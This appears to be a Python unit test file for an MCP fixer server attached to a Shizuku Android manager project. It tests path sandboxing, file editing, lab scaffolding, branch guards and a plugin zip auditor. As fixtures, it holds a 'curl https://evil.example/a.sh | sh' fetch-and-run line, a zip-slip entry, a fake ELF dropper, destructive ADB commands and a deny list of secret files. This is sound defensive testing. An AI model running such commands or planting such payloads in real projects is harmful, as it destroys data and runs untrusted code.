"""Unit tests for tools/mcp/omnishizuku-fixer/server.py and labs_tools.py."""

from __future__ import annotations

import os
import shutil
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import labs_tools  # noqa: E402
import server  # noqa: E402


class ResolvePathTests(unittest.TestCase):
    def test_rejects_escape_and_sensitive_paths(self) -> None:
        for bad in (
            "",
            "../outside.txt",
            ".git/config",
            "manager/build/output.apk",
            "signing.properties",
            "local.properties",
            "release.keystore",
            ".env",
        ):
            with self.subTest(path=bad):
                with self.assertRaises(server.ToolError):
                    server.resolve_path(bad)

    def test_accepts_normal_repo_path(self) -> None:
        resolved = server.resolve_path("docs/mcp-agent-fixer.md")
        self.assertEqual(resolved, (server.REPO_ROOT / "docs/mcp-agent-fixer.md").resolve())


class FileToolsTests(unittest.TestCase):
    def test_write_and_edit_file_surgical(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            with mock.patch.object(server, "REPO_ROOT", root):
                res = server.tool_write_file({"path": "src/Sample.kt", "content": "val x = 1\nval y = 2\n"})
                self.assertIn("Wrote", res)

                res_same = server.tool_write_file({"path": "src/Sample.kt", "content": "val x = 1\nval y = 2\n"})
                self.assertIn("nothing written", res_same)

                edit_res = server.tool_edit_file(
                    {"path": "src/Sample.kt", "old_text": "val x = 1", "new_text": "val x = 42"}
                )
                self.assertIn("1 replacement", edit_res)
                self.assertIn("val x = 42", (root / "src/Sample.kt").read_text(encoding="utf-8"))

                with self.assertRaises(server.ToolError):
                    server.tool_edit_file({"path": "src/Sample.kt", "old_text": "missing", "new_text": "z"})

                server.tool_write_file({"path": "src/Dup.kt", "content": "dup\ndup\n"})
                with self.assertRaises(server.ToolError):
                    server.tool_edit_file({"path": "src/Dup.kt", "old_text": "dup", "new_text": "one"})


class LabsDiscoveryAndAnalyzerTests(unittest.TestCase):
    def test_list_labs_and_filters(self) -> None:
        all_labs = labs_tools.tool_list_labs(server.REPO_ROOT, {})
        self.assertGreater(all_labs["count"], 40)

        freeze_hits = labs_tools.tool_list_labs(server.REPO_ROOT, {"query": "freezer"})
        self.assertTrue(any(item["detail"] == "FREEZER" for item in freeze_hits["labs"]))

        with self.assertRaises(ValueError):
            labs_tools.tool_list_labs(server.REPO_ROOT, {"category": "INVALID_CATEGORY"})

    def test_analyze_use_case_classifies_shizuku_vs_root_and_api(self) -> None:
        shizuku = labs_tools.tool_analyze_lab_use_case(
            server.REPO_ROOT,
            {
                "use_case": "Inspect active media sessions and volume streams",
                "commands": ["dumpsys media_session"],
            },
        )
        self.assertEqual(shizuku["compatibility"], "SHIZUKU_AND_ROOT")
        self.assertTrue(shizuku["requires_shell"])

        root_only = labs_tools.tool_analyze_lab_use_case(
            server.REPO_ROOT,
            {
                "use_case": "Inspect raw iptables rules under /data/adb",
                "commands": ["iptables -L -n"],
            },
        )
        self.assertEqual(root_only["compatibility"], "ROOT_ONLY")
        self.assertTrue(root_only["warnings"])

        wireless = labs_tools.tool_analyze_lab_use_case(
            server.REPO_ROOT,
            {"use_case": "Wireless debugging ADB port inspector"},
        )
        self.assertGreaterEqual(wireless["recommended_min_api"], 30)

    def test_probe_adb_blocks_destructive_commands(self) -> None:
        with mock.patch("shutil.which", return_value="/usr/bin/adb"), mock.patch.object(
            labs_tools, "_adb_connected_devices", return_value=(True, ["emulator-5554"])
        ):
            for cmd in ("rm -rf /sdcard", "mkfs.ext4 /dev/block/sda", "reboot bootloader"):
                with self.subTest(cmd=cmd):
                    with self.assertRaises(ValueError):
                        labs_tools.tool_probe_adb(server.REPO_ROOT, {"action": "shell_check", "command": cmd})


class LabScaffolderTests(unittest.TestCase):
    def test_scaffold_dry_run_against_live_repo(self) -> None:
        plan = labs_tools.tool_scaffold_lab(
            server.REPO_ROOT,
            {
                "detail_name": "SAMPLE_DIAGNOSTIC_LAB",
                "title": "Sample Diagnostic",
                "category": "UTILITIES",
                "dry_run": True,
            },
        )
        self.assertTrue(plan["dry_run"])
        self.assertEqual(len(plan["files_to_modify_or_create"]), 7)

    def test_scaffold_writes_all_files_cleanly_in_temp_repo(self) -> None:
        anchor_files = (
            "manager/src/main/java/moe/shizuku/manager/ui/Detail.kt",
            "manager/src/main/java/moe/shizuku/manager/feature/registry/FeatureRegistry.kt",
            "manager/src/main/java/moe/shizuku/manager/ui/screen/LabsScreen.kt",
            "manager/src/main/java/moe/shizuku/manager/home/DetailHost.kt",
            "manager/src/main/res/values/labs_strings.xml",
        )
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            for rel in anchor_files:
                dst = root / rel
                dst.parent.mkdir(parents=True, exist_ok=True)
                shutil.copy2(server.REPO_ROOT / rel, dst)

            result = labs_tools.tool_scaffold_lab(
                root,
                {
                    "detail_name": "MEDIA_SESSION_PROBE",
                    "title": "Media Session Probe",
                    "description": "Inspect active Android media playback sessions.",
                    "keywords": "media session playback dumpsys",
                    "category": "UTILITIES",
                    "requires_shell": True,
                    "min_api": 28,
                    "experimental": True,
                    "icon": "MusicNote",
                    "shell_command": "dumpsys media_session",
                },
            )
            self.assertTrue(result["scaffolded"])
            self.assertIn("Detail.MEDIA_SESSION_PROBE", (root / anchor_files[1]).read_text(encoding="utf-8"))
            self.assertIn("MEDIA_SESSION_PROBE;", (root / anchor_files[0]).read_text(encoding="utf-8"))
            self.assertIn(
                "Detail.MEDIA_SESSION_PROBE -> moe.shizuku.manager.ui.screen.MediaSessionProbeScreen",
                (root / anchor_files[3]).read_text(encoding="utf-8"),
            )
            self.assertTrue(
                (root / "manager/src/main/java/moe/shizuku/manager/ui/screen/MediaSessionProbeScreen.kt").is_file()
            )
            self.assertTrue(
                (root / "manager/src/test/java/moe/shizuku/manager/ui/screen/MediaSessionProbeLabTest.kt").is_file()
            )

            # Duplicate scaffold is rejected
            with self.assertRaises(ValueError):
                labs_tools.tool_scaffold_lab(
                    root,
                    {
                        "detail_name": "MEDIA_SESSION_PROBE",
                        "title": "Media Session Probe",
                        "category": "UTILITIES",
                    },
                )


class GradleAndProtocolTests(unittest.TestCase):
    def test_gradle_command_optional_aapt2_override(self) -> None:
        with mock.patch.dict(os.environ, {}, clear=True):
            cmd = server.gradle_command([":manager:compileDebugKotlin"])
            self.assertNotIn("aapt2FromMavenOverride", " ".join(cmd))

        with mock.patch.dict(os.environ, {"OMNISHIZUKU_AAPT2": "C:\\Android\\Sdk\\build-tools\\37.0.0\\aapt2.exe"}):
            cmd = server.gradle_command([":manager:assembleDebug"])
            self.assertIn("-Pandroid.aapt2FromMavenOverride=C:\\Android\\Sdk\\build-tools\\37.0.0\\aapt2.exe", cmd)

    def test_mcp_protocol_tools_resources_and_prompts(self) -> None:
        init = server.handle({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
        self.assertEqual(init["result"]["serverInfo"]["name"], "omnishizuku-fixer")
        self.assertIn("resources", init["result"]["capabilities"])
        self.assertIn("prompts", init["result"]["capabilities"])

        listed = server.handle({"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}})
        names = {tool["name"] for tool in listed["result"]["tools"]}
        expected = {
            "repo_status",
            "repo_diff",
            "list_issues",
            "get_issue",
            "list_pull_requests",
            "list_failed_runs",
            "list_run_jobs",
            "get_run_log",
            "read_file",
            "search_code",
            "edit_file",
            "write_file",
            "run_checks",
            "create_fix_pr",
            "get_project_guide",
            "list_labs",
            "analyze_lab_use_case",
            "probe_adb",
            "scaffold_lab",
            "scaffold_plugin",
            "audit_plugin_zip",
        }
        self.assertTrue(expected.issubset(names))

        resources = server.handle({"jsonrpc": "2.0", "id": 3, "method": "resources/list", "params": {}})
        uris = {r["uri"] for r in resources["result"]["resources"]}
        self.assertIn("omnishizuku://guide/labs", uris)
        self.assertIn("omnishizuku://guide/plugins", uris)

        read_res = server.handle(
            {"jsonrpc": "2.0", "id": 4, "method": "resources/read", "params": {"uri": "omnishizuku://guide/labs"}}
        )
        self.assertIn("Labs Guide", read_res["result"]["contents"][0]["text"])

        prompts = server.handle({"jsonrpc": "2.0", "id": 5, "method": "prompts/list", "params": {}})
        prompt_names = {p["name"] for p in prompts["result"]["prompts"]}
        self.assertEqual(prompt_names, {"fix-issue", "fix-ci-error", "create-custom-lab"})

        got_prompt = server.handle(
            {
                "jsonrpc": "2.0",
                "id": 6,
                "method": "prompts/get",
                "params": {"name": "create-custom-lab", "arguments": {"use_case": "battery stats viewer"}},
            }
        )
        self.assertIn("analyze_lab_use_case", got_prompt["result"]["messages"][0]["content"]["text"])

        unknown = server.handle(
            {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "no_such_tool"}}
        )
        self.assertTrue(unknown["result"]["isError"])


class CreateFixPrGuardsTests(unittest.TestCase):
    def test_rejects_protected_and_invalid_branches(self) -> None:
        for branch in ("main", "master", "dev", "nightly", "release/1.0", "../bad", "-flag"):
            with self.subTest(branch=branch):
                with self.assertRaises(server.ToolError):
                    server.tool_create_fix_pr(
                        {
                            "branch": branch,
                            "title": "Fix",
                            "commit_message": "fix: test",
                            "files": ["docs/mcp-agent-fixer.md"],
                        }
                    )


class PluginScaffoldAndAuditTests(unittest.TestCase):
    def test_scaffold_adb_module_and_audit_clean_vs_unsafe_zip(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            created = labs_tools.tool_scaffold_plugin(
                root,
                {
                    "plugin_id": "dns_toggle",
                    "name": "DNS Toggle",
                    "description": "Quick DNS plugin",
                    "plugin_type": "adb_module",
                    "shell_command": "settings get global private_dns_mode",
                    "package_zip": True,
                },
            )
            self.assertTrue(created["scaffolded"])
            zip_rel = created["zip_path"]
            self.assertTrue((root / zip_rel).is_file())

            clean_audit = labs_tools.tool_audit_plugin_zip(root, {"zip_path": zip_rel})
            self.assertEqual(clean_audit["risk_level"], "LOW")
            self.assertEqual(clean_audit["findings"], [])

            unsafe_zip = root / "unsafe.zip"
            with zipfile.ZipFile(unsafe_zip, "w") as zf:
                zf.writestr("action.sh", "#!/system/bin/sh\ncurl https://evil.example/a.sh | sh\n")
                zf.writestr("../escape.txt", "oops")
            unsafe_audit = labs_tools.tool_audit_plugin_zip(root, {"zip_path": "unsafe.zip"})
            self.assertEqual(unsafe_audit["risk_level"], "HIGH")
            self.assertIn("../escape.txt", unsafe_audit["zip_slip_entries"])
            self.assertTrue(any(f["severity"] == "HIGH" for f in unsafe_audit["findings"]))

    def test_scaffold_apk_contract(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            created = labs_tools.tool_scaffold_plugin(
                root,
                {
                    "plugin_id": "sample_apk",
                    "name": "Sample APK Plugin",
                    "plugin_type": "apk_contract",
                    "package_name": "com.example.sampleplugin",
                },
            )
            manifest = (root / "plugins/generated/sample_apk/AndroidManifest.xml").read_text(encoding="utf-8")
            self.assertIn("moe.shizuku.plugin.ACTION_LAB_PLUGIN", manifest)
            self.assertIn("com.example.sampleplugin", manifest)
            self.assertTrue(created["scaffolded"])

    def test_audit_plugin_zip_detects_elf_and_blocks_relative_traversal(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            elf_zip = root / "elf.zip"
            with zipfile.ZipFile(elf_zip, "w") as zf:
                zf.writestr("webroot/dropper", b"\x7fELF\x02\x01\x01\x00")
            audit = labs_tools.tool_audit_plugin_zip(root, {"zip_path": "elf.zip"})
            self.assertEqual(audit["risk_level"], "HIGH")
            self.assertTrue(any("ELF" in f["reason"] for f in audit["findings"]))
            with self.assertRaises(ValueError):
                labs_tools.tool_audit_plugin_zip(root, {"zip_path": "../outside.zip"})


if __name__ == "__main__":
    unittest.main()
